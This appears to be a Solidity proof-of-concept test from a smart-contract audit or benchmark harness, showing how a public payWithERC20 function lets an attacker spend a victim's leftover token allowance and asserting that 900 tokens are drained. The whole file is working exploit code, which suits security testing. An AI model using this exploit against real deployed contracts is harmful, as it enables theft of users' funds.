// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9104_L04_r2 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        // Admin configures payment token and createAgent cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim approves Blueprint for 1000 tokens (normal setup)
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        // Victim performs a normal top-up of 100 tokens, leaving 900 residual allowance
        vm.prank(victim);
        blueprint.userTopUp(address(mockToken), 100e18);

        // Attacker front-runs the victim's pending approve(2000) by spending the
        // residual 900 allowance via the protocol's public payWithERC20
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 900e18, victim, attacker);

        assertEq(mockToken.balanceOf(attacker), 900e18, "attacker did not drain residual allowance");
        assertEq(mockToken.balanceOf(victim), 0, "victim residual funds not drained");
    }
}

